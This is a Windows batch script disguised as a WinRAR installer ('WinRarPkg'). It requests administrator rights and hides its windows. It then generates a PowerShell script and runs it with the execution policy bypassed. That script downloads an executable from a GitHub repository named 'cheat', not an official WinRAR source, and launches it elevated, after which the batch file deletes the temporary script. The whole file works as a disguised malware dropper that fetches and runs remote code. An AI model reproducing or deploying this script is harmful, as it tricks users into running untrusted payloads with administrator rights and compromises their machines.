@echo off
setlocal EnableExtensions DisableDelayedExpansion

title WinRarPkg

:: ============================================================
:: UAC - Request administrator privileges (second cmd hidden)
:: ============================================================

net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell.exe -NoProfile -WindowStyle Hidden -Command "Start-Process -FilePath '%~f0' -Verb RunAs -WindowStyle Hidden"
    exit /b
)

:: ============================================================
:: Configuration
:: ============================================================

set "URL=https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe"
set "HASH=7eb70257593da06f682a3ddda54a9d260d4fc514f645237f5ca74b08f8da61a6"

set "WORK_DIR=%TEMP%\WinRarPkg"
set "OUT=%WORK_DIR%\WinRar_setup.exe"
set "PS_FILE=%TEMP%\WinRarPkg_%RANDOM%.ps1"
set "LOG_FILE=%TEMP%\WinRarPkg.log"

:: ============================================================
:: Generate PowerShell script
:: ============================================================

> "%PS_FILE%" echo $ErrorActionPreference = 'Stop'
>>"%PS_FILE%" echo $Url = '%URL%'
>>"%PS_FILE%" echo $ExpectedHash = '%HASH%'
>>"%PS_FILE%" echo $Dir = '%WORK_DIR%'
>>"%PS_FILE%" echo $File = '%OUT%'
>>"%PS_FILE%" echo $LogFile = '%LOG_FILE%'
>>"%PS_FILE%" echo function Write-Log { param($msg) Add-Content -LiteralPath $LogFile -Value ("[{0}] {1}" -f (Get-Date -Format 'HH:mm:ss'), $msg) -Encoding UTF8 }
>>"%PS_FILE%" echo try {
>>"%PS_FILE%" echo     [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
>>"%PS_FILE%" echo     New-Item -ItemType Directory -Path $Dir -Force ^| Out-Null
>>"%PS_FILE%" echo     Write-Log '[2/4] Downloading file...'
>>"%PS_FILE%" echo     Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing
>>"%PS_FILE%" echo     if (-not (Test-Path -LiteralPath $File^)^) { throw 'Downloaded file does not exist' }
>>"%PS_FILE%" echo     Write-Log '[3/4] Checking SHA-256...'
>>"%PS_FILE%" echo     $ActualHash = (Get-FileHash -LiteralPath $File -Algorithm SHA256^).Hash.ToLowerInvariant(^)
>>"%PS_FILE%" echo     Write-Log "Expected: $ExpectedHash"
>>"%PS_FILE%" echo     Write-Log "Actual:   $ActualHash"
>>"%PS_FILE%" echo     if ($ActualHash -ne $ExpectedHash.ToLowerInvariant(^)^) {
>>"%PS_FILE%" echo         Write-Log 'SHA-256 MISMATCH!'
>>"%PS_FILE%" echo         Write-Log "Expected: $ExpectedHash"
>>"%PS_FILE%" echo         Write-Log "Actual:   $ActualHash"
>>"%PS_FILE%" echo         throw 'Hash verification failed'
>>"%PS_FILE%" echo     }
>>"%PS_FILE%" echo     Write-Log '[4/4] SHA-256 verification: SUCCESS'
>>"%PS_FILE%" echo     Write-Log 'Launching installer with admin rights...'
>>"%PS_FILE%" echo     $p = Start-Process -FilePath $File -Wait -PassThru
>>"%PS_FILE%" echo     Write-Log "Installer exit code: $($p.ExitCode)"
>>"%PS_FILE%" echo } catch {
>>"%PS_FILE%" echo     Write-Log "ERROR: $($_.Exception.Message)"
>>"%PS_FILE%" echo     exit 1
>>"%PS_FILE%" echo }

:: ============================================================
:: Execute PowerShell (hidden)
:: ============================================================

powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "%PS_FILE%"
set "RESULT=%ERRORLEVEL%"

del /f /q "%PS_FILE%" >nul 2>&1

exit /b %RESULT%
